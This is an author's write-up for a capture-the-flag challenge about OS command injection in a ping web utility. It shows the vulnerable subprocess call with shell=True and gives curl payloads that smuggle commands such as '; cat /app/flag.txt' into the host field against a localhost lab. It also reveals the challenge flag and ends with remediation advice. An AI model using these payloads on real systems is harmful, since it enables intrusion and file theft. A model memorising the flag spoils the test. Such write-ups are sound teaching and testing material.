# AUTHOR_WRITEUP — Command Me (Challenge 10)

## 1. Challenge Overview
Ping utility. User POST `host` to `/check`. Server does `subprocess.check_output(f"ping -c 1 {host} 2>&1", shell=True)`. Straight command injection.

## 2. Intended Vulnerability
OS Command Injection — shell injection via unsanitized string interpolation with `shell=True`.

## 3. Vulnerable Code
`app.py:check()`:
```python
cmd = f"ping -c 1 {host} 2>&1"
out = subprocess.check_output(cmd, shell=True, timeout=5)
```
No escaping, no `shlex.quote`, no allowlist. `host` is attacker-controlled.

## 4. Why it is Vulnerable
`host` concatenated into shell string and executed via `shell=True`. Shell metacharacters `;`, `&`, `|`, `` ` ``, `$(...)` allow chaining. Even after ping fails, `CalledProcessError` branch still returns attacker-controlled command output (e.output). Only `[:200]` truncation but flag fits.

## 5. Intended Attack Path
```
GET / → POST /check host=127.0.0.1 (normal ping)
  → POST host=127.0.0.1; cat /app/flag.txt → output contains flag after ping output
  → POST host=`cat /app/flag.txt` variants also work
```

## 6. Example Exploitation
```bash
curl -X POST -d "host=127.0.0.1; cat /app/flag.txt" http://localhost:8010/check
# → PING 127.0.0.1 ... + OWL{c0mm4nd_1nj3ct10n_pwn3d_3b5f2c}
curl -X POST -d "host=127.0.0.1 && cat /app/flag.txt" http://localhost:8010/check
curl -X POST --data-urlencode "host=; cat /app/flag.txt" http://localhost:8010/check
# also: host=127.0.0.1|cat\ /app/flag.txt
```

## 7. Flag Location
`/app/flag.txt` → `OWL{c0mm4nd_1nj3ct10n_pwn3d_3b5f2c}`. Not in homepage/JS. Only via injected `cat`.

## 8. Expected Result
Response `<pre>` contains ping output + flag.

## 9. Difficulty Reasoning
Medium: one-step `; cat` chain. No filter bypass, no encoding, no blind. Harder than Easy because need to reason output is merged and truncation exists, but still single payload.

## 10. Remediation
- Avoid `shell=True`. Use list args: `subprocess.run(["ping","-c","1",host])` with allowlist.
- Validate host: `re.match(r'^[a-zA-Z0-9.-]+$', host)` or `ipaddress` + `socket.gethostbyname` check. Reject `; & | $ ( )`.
- Run with least privilege, no extra shell utils, timeout.
